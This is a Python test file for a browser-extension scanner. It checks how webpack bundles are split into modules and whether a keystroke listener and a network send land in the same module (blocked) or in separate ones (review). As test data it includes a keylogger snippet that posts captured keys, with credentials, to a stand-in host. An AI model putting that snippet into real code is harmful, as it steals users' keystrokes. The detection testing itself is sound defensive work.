"""Two modules of a bundled file count like the two files they were before."""

import json

import pytest

from extension_shield.core.analyzers import bundle_modules
from extension_shield.core.analyzers.sast import JavaScriptAnalyzer, _places_in_bytes
from extension_shield.scoring import gates
from tests.api.test_decision_table_fields import _row
from tests.api.test_table_replay_decoupled import _served
from tests.core.test_semgrep_arguments import requires_semgrep
from tests.rules import crafted_scan
from tests.scoring.test_evidence_bundles import _state

# What webpack 4 and 5 write around two modules, small and for development.
BUNDLES = {
    "webpack 5": """(()=>{var e={101:(e,t,n)=>{FIRST},202:(e,t,n)=>{SECOND}},t={};function n(r){var o=t[r];
if(void 0!==o)return o.exports;var i=t[r]={exports:{}};return e[r](i,i.exports,n),i.exports}n(101),n(202)})();""",
    "webpack 5 with methods": """(()=>{"use strict";var e={101(e,t){FIRST},202(){SECOND}},t={};!function n(r){
var o=t[r];if(void 0!==o)return o.exports;var i=t[r]={id:r,loaded:!1,exports:{}};
return e[r].call(i.exports,i,i.exports,n),i.loaded=!0,i.exports}(101)})();""",
    "webpack 5 for development": """/******/ (() => { // webpackBootstrap
/******/ 	var __webpack_modules__ = ({

/***/ "./src/first.js":
/*!**********************!*\\
  !*** ./src/first.js ***!
  \\**********************/
/***/ ((module, exports, __webpack_require__) => {

FIRST

/***/ }),

/***/ "./src/second.js":
/***/ (function(module) {

SECOND

/***/ })

/******/ 	});
/******/ 	// The module cache
/******/ 	var __webpack_module_cache__ = {};
/******/ 	// The require function
/******/ 	function __webpack_require__(moduleId) {
/******/ 		// Check if module is in cache
/******/ 		var cachedModule = __webpack_module_cache__[moduleId];
/******/ 		if (cachedModule !== undefined) {
/******/ 			return cachedModule.exports;
/******/ 		}
/******/ 		// Create a new module (and put it into the cache)
/******/ 		var module = __webpack_module_cache__[moduleId] = {
/******/ 			// no module.id needed
/******/ 			exports: {}
/******/ 		};
/******/ 		// Execute the module function
/******/ 		__webpack_modules__[moduleId](module, module.exports, __webpack_require__);
/******/ 		return module.exports;
/******/ 	}
/******/ 	var __webpack_exports__ = __webpack_require__("./src/first.js");
/******/ })();
""",
    "webpack 4": """!function(e){var t={};function n(r){if(t[r])return t[r].exports;var o=t[r]={i:r,l:!1,exports:{}};
return e[r].call(o.exports,o,o.exports,n),o.l=!0,o.exports}n.m=e,n(n.s=0)}([function(e,t,n){FIRST},,function(e,t){SECOND}]);""",
    "part of a webpack 5 bundle": """"use strict";(self.webpackChunktool=self.webpackChunktool||[]).push([[7],
{101:(e,t,n)=>{FIRST},202:function(e){SECOND}}]);""",
    "part of a webpack 4 bundle": """(window["webpackJsonptool"]=window["webpackJsonptool"]||[]).push([["main"],
{"./src/first.js":function(e,t,n){FIRST},"./src/second.js":function(e,t,n){SECOND}},[["./src/first.js","runtime"]]]);""",
}
# The end of a module and the start of another. In a text it is neither.
BORDER = "},9:(e)=>{"
# A regular expression that holds this text, and a division in front of a string that holds
# it. In each, the brackets fit also when the first "/" is read as the other one.
REGEX = f"/{BORDER}/.y;//\n"
DIVISION = f"/ 2 + '/' + '{BORDER};//'\n"
FILE_WITH_FUNCTIONS = "function first() { FIRST }\nfunction second() { SECOND }\nfirst(); second();\n"
LISTEN = "document.addEventListener('keydown', function (event) { window.pressed = event.key; });"
SEND = "fetch('https://collect.example/in', { method: 'POST', credentials: 'include', body: window.pressed });"


def fill(form, first, second):
    return form.replace("FIRST", first).replace("SECOND", second)


def parts(script):
    script = script.encode()
    return [script[start:end].decode() for start, end in bundle_modules.modules(script)]


@pytest.mark.parametrize("form", BUNDLES)
def test_each_function_in_the_table_of_a_bundle_is_a_module(form):
    first, second = parts(fill(BUNDLES[form], "one()", "two()"))
    assert "one()" in first and "two()" not in first
    assert "two()" in second and "one()" not in second
    assert first[-1] == second[-1] == "}"


def test_a_bundle_inside_a_module_has_modules_of_its_own():
    inner = fill(BUNDLES["webpack 4"], "one()", "two()")
    found = parts(fill(BUNDLES["webpack 5"], inner, "three()"))
    assert [("one()" in part, "two()" in part, "three()" in part) for part in found] == [
        (True, True, False), (True, False, False), (False, True, False), (False, False, True),
    ]


@pytest.mark.parametrize("text", [
    f"'{BORDER}'", f'"\\"{BORDER}"', f"`{BORDER}${{ [`{BORDER}`, '}}'].join(`${{1}}{BORDER}`) }}`", "/[/}]\\/}/g",
    f"// {BORDER}\n", f"/* {BORDER} */", "x-->0",
    *(before + REGEX for before in ("x = ", "if (x) ", "return ", "x = y+++", "x = !++")),
    *(before + DIVISION for before in (
        "x = y ", "x = y() ", "x = y[0] ", "x = y++ ", "x = y.return ", "x = '' ", "x = /y/ ", "x = y /* z */ ",
    )),
])
def test_a_bracket_in_a_text_is_no_bracket_of_the_code(text):
    first, second = parts(fill(BUNDLES["webpack 5"], f"{text};\none()", "two()"))
    assert "one()" in first and "two()" in second


@pytest.mark.parametrize("script", [
    FILE_WITH_FUNCTIONS,
    # A table of functions that no loader reads.
    "var actions = {101: (e, t, n) => {FIRST}, 202: (e, t, n) => {SECOND}}; actions[key](a, a.exports, b);",
    "(window.queue = window.queue || []).push([[7], {101: (e, t, n) => {FIRST}, 202: (e) => {SECOND}}]);",
    # A table with something else in it.
    BUNDLES["webpack 5"].replace("202:(e,t,n)=>{SECOND}", "202:run((e,t,n)=>{SECOND})"),
    BUNDLES["webpack 5"].replace("202:(e,t,n)", "202:(e,t,n,r)"),
    BUNDLES["webpack 5"].replace("202:(e,t,n)=>{SECOND}", "...{202:(e,t,n)=>{SECOND}}"),
    BUNDLES["webpack 4"].replace(",,", ",'',"),
    # Another table than the one the loader reads.
    BUNDLES["webpack 5"].replace("return e[r](", "return a[r]("),
    BUNDLES["webpack 5"].replace("return e[r](i,i.exports,n)", "return e[r](o,i.exports,n)"),
    # The text of a bundle, not a bundle.
    "var text = `" + BUNDLES["webpack 5"] + "`; FIRST; SECOND;",
    "/* " + BUNDLES["webpack 5"] + " */ FIRST; SECOND;",
    "x = // " + BUNDLES["part of a webpack 5 bundle"].replace("]);", ""),
])
def test_a_script_that_is_no_bundle_has_no_modules(script):
    assert parts(fill(script, "one()", "two()")) == []


@pytest.mark.parametrize("text", [
    f"function x() {{}} {REGEX}", "x = {} /2/ 1", f"await {REGEX}", f"x\n++{REGEX}", f"var x\n{REGEX}", "x\n/ 2",
    f"<!-- {BORDER}", f"\n--> {BORDER}",
    "'", "`${", "/* }", "(", "}", "[}", "x = \\u0061",
])
def test_a_bundle_that_cannot_be_read_for_certain_has_no_modules(text):
    assert parts(fill(BUNDLES["webpack 5"], "one()", f"two();{text}")) == []


def test_a_bundle_with_a_bracket_left_open_has_no_modules():
    assert parts(fill(BUNDLES["webpack 5"], "one()", "two()") + "(") == []


def test_a_script_with_too_many_brackets_has_no_modules(monkeypatch):
    script = fill(BUNDLES["webpack 5"], "one([[[]]])", "two()")
    assert len(parts(script)) == 2
    monkeypatch.setattr(bundle_modules, "_DEEPEST", 5)
    assert parts(script) == []
    monkeypatch.undo()
    monkeypatch.setattr(bundle_modules, "_MOST_BRACKETS", 20)
    assert parts(script) == []


def test_a_place_is_held_by_the_smallest_module_around_all_of_it():
    inner = fill(BUNDLES["webpack 4"], "one()", "two()")
    script = ("/* é */" + fill(BUNDLES["webpack 5"], inner, "three()")).encode()
    outer, one, two, three = bundle_modules.modules(script)

    def held(first, last):
        place = script.index(first), script.index(last) + len(last)
        return bundle_modules.holding([place], script).get(place)

    assert held(b"one()", b"one()") == one and held(b"two()", b"two()") == two
    assert held(b"three()", b"three()") == three
    assert held(b"one()", b"two()") == outer
    assert held(b"one()", b"three()") is held(b"n(202)", b"n(202)") is None


def package(root, files):
    """The analyzer's result for a package whose content scripts are ``files``."""
    manifest = {"manifest_version": 3, "name": "Tool", "version": "1.0", "content_scripts": [
        {"matches": ["https://site.example/*"], "js": list(files)},
    ]}
    (root / "manifest.json").write_text(json.dumps(manifest))
    for name, text in files.items():
        (root / name).write_bytes(text.encode())
    result = JavaScriptAnalyzer().analyze(str(root), manifest=manifest)
    assert not result["scan_error"]
    return manifest, result


def one_match_each(monkeypatch, *texts):
    """A scan that reports a match on each of the ``texts`` it finds in a file, in bytes as Semgrep does."""
    def batch(file_paths, extension_dir, config, timeout=0, as_script=frozenset(), jobs=1):
        found = {}
        for path in file_paths:
            with open(path, "rb") as handle:
                script = handle.read()
            found[JavaScriptAnalyzer._get_relative_path(path, extension_dir)] = [
                {"check_id": "x.keylogger", "extra": {}, "start": {"line": 1, "offset": at},
                 "end": {"line": 1, "offset": at + len(text)}}
                for text in texts for at in [script.find(text.encode())] if at >= 0
            ]
        return found

    monkeypatch.setattr(JavaScriptAnalyzer, "_run_semgrep_batch_scan", staticmethod(batch))


def test_the_scan_records_the_module_of_each_match(tmp_path, monkeypatch):
    one_match_each(monkeypatch, "one()", "two()", "three()")
    bundle = BUNDLES["webpack 5"]
    files = {
        "a.js": fill(bundle, "one();two()", "three()"),
        "one module.js": fill(bundle, "one();two()", ""),
        "no bundle.js": fill(FILE_WITH_FUNCTIONS, "one()", "two()"),
    }
    _, result = package(tmp_path, files)
    first, second = [list(module) for module in bundle_modules.modules(files["a.js"].encode())]
    one, two, three = [
        [files["a.js"].index(text), files["a.js"].index(text) + len(text)] for text in ("one()", "two()", "three()")
    ]
    assert result["flow_coverage"]["bundle_modules"] == {"a.js": [[one, first], [two, first], [three, second]]}


@pytest.mark.parametrize("before, alike", [("/* e */", True), ("/* é */", False), ("/* e */\r\n", False)])
def test_a_match_counted_in_characters_is_recorded_only_where_bytes_give_the_same(
    tmp_path, monkeypatch, before, alike
):
    one_match_each(monkeypatch, "one()", "two()")
    script = before + fill(BUNDLES["webpack 5"], "one()", "two();fetch('https://api.example/items')")
    _, result = package(tmp_path, {"a.js": script})
    assert [finding.get("offset_unit") for finding in result["sast_findings"]["a.js"]] == [None, None, "character"]
    recorded = [script.encode()[start:end] for (start, end), _ in result["flow_coverage"]["bundle_modules"]["a.js"]]
    assert recorded[:2] == [b"one()", b"two()"]
    assert [text.startswith(b"fetch(") for text in recorded[2:]] == ([True] if alike else [])


def test_a_place_that_stands_for_two_matches_is_left_out():
    place = {"start": {"offset": 5}, "end": {"offset": 9}}
    findings = [place, {**place, "offset_unit": "character"}, {"start": {"offset": 20}, "end": {"offset": 25}}]
    assert _places_in_bytes(findings, "é".encode()) == {(20, 25)}
    assert _places_in_bytes(findings, b"e") == {(5, 9), (20, 25)}


def test_a_script_whose_reading_fails_counts_as_one_part(tmp_path, monkeypatch):
    def fail(places, script):
        raise RuntimeError("no result")

    one_match_each(monkeypatch, "one()", "two()")
    monkeypatch.setattr(bundle_modules, "holding", fail)
    _, result = package(tmp_path, {"a.js": fill(BUNDLES["webpack 5"], "one()", "two()")})
    assert len(result["sast_findings"]["a.js"]) == 2
    assert "bundle_modules" not in result["flow_coverage"]


@pytest.fixture(scope="module")
def outcomes(tmp_path_factory):
    """One package whose files hold the listener and the send, and the outcome for each file."""
    files = {}
    for form, bundle in {**BUNDLES, "file": FILE_WITH_FUNCTIONS}.items():
        files[form, "apart"] = fill(bundle, LISTEN, SEND)
        files[form, "together"] = fill(bundle, LISTEN + SEND, "")
    names = {key: f"{number}.js" for number, key in enumerate(files)}
    manifest, result = package(
        tmp_path_factory.mktemp("package"), {name: files[key] for key, name in names.items()}
    )
    return {
        key: crafted_scan.scan(manifest, javascript={
            **result, "sast_findings": {name: result["sast_findings"][name]}, "flow_findings": {},
        })
        for key, name in names.items()
    }


def rules(outcome):
    found = outcome.bundle["signal_pack"]["sast"]["deduped_findings"]
    return {finding["check_id"].rsplit(".", 1)[-1] for finding in found}


@requires_semgrep
@pytest.mark.parametrize("form", BUNDLES)
def test_a_listener_and_a_send_in_two_modules_are_reviewed(outcomes, form):
    apart = outcomes[form, "apart"]
    assert (apart.verdict, apart.row) == ("NEEDS_REVIEW", "R4")
    assert {"keylogger", "fetch_credentials_include"} <= rules(apart)
    assert "PURPOSE_MISMATCH.keys_with_send" in apart.conditions
    assert "PURPOSE_MISMATCH.keys_sent" not in apart.conditions


@requires_semgrep
@pytest.mark.parametrize("form", [*BUNDLES, "file"])
def test_a_listener_and_a_send_in_one_module_or_one_file_block(outcomes, form):
    together = outcomes[form, "together"]
    assert (together.verdict, together.row) == ("BLOCK", "R3")
    assert "PURPOSE_MISMATCH.keys_sent" in together.conditions


@requires_semgrep
def test_two_functions_of_a_file_are_one_part(outcomes):
    apart = outcomes["file", "apart"]
    assert (apart.verdict, apart.row) == ("BLOCK", "R3")


APART = [50, 250], [250, 500]
TOGETHER = [50, 500], [50, 500]


def close_together(read, send, modules=None):
    """The analyzer's result for a read and a send close together in one file, in these modules."""
    result = crafted_scan.analyzer_output(
        [crafted_scan.raw_finding(read, at=100), crafted_scan.raw_finding(send, at=300)]
    )
    if modules:
        held = zip(([100, 120], [300, 320]), modules)
        result["flow_coverage"]["bundle_modules"] = {"content.js": [list(pair) for pair in held]}
    return result


@pytest.mark.parametrize("listing", [crafted_scan.LISTING, None], ids=["store page", "upload"])
@pytest.mark.parametrize("read", sorted(gates._PM_SECRET_READ | gates._PM_KEY_CAPTURE))
def test_every_read_and_send_in_two_modules_are_reviewed(read, listing):
    for send in sorted(gates._PM_EXFIL - gates._PM_NOT_A_SEND):
        apart = crafted_scan.scan(javascript=close_together(read, send, APART), listing=listing)
        together = crafted_scan.scan(javascript=close_together(read, send, TOGETHER), listing=listing)
        assert (apart.verdict, together.verdict) == ("NEEDS_REVIEW", "BLOCK"), send
        assert rules(apart) == rules(together) >= {read, send}


@pytest.mark.parametrize("sends", [(200, 300), (300, 200)])
def test_a_send_in_the_module_of_the_listener_counts_beside_one_in_another_module(sends):
    first, second = [50, 250], [250, 500]
    result = crafted_scan.analyzer_output([
        crafted_scan.raw_finding("keylogger", at=100),
        *(crafted_scan.raw_finding("fetch_credentials_include", at=at) for at in sends),
    ])
    result["flow_coverage"]["bundle_modules"] = {
        "content.js": [[[100, 120], first], [[200, 220], first], [[300, 320], second]],
    }
    outcome = crafted_scan.scan(javascript=result)
    assert (outcome.verdict, outcome.row) == ("BLOCK", "R3")


@pytest.mark.parametrize("modules, verdict", [(APART, "NEEDS_REVIEW"), (TOGETHER, "BLOCK"), (None, "BLOCK")])
def test_a_saved_report_is_decided_again_from_the_modules_it_recorded(modules, verdict):
    state = _state()
    state["analysis_results"]["javascript_analysis"] = close_together(
        "keylogger", "fetch_credentials_include", modules
    )
    row = _row(state)
    assert row["governance_bundle"]["decision"]["final_verdict"] == verdict
    served = _served(row)
    assert served["final_verdict"] == verdict
    assert "replay_status" not in served["governance_bundle"]["decision"]
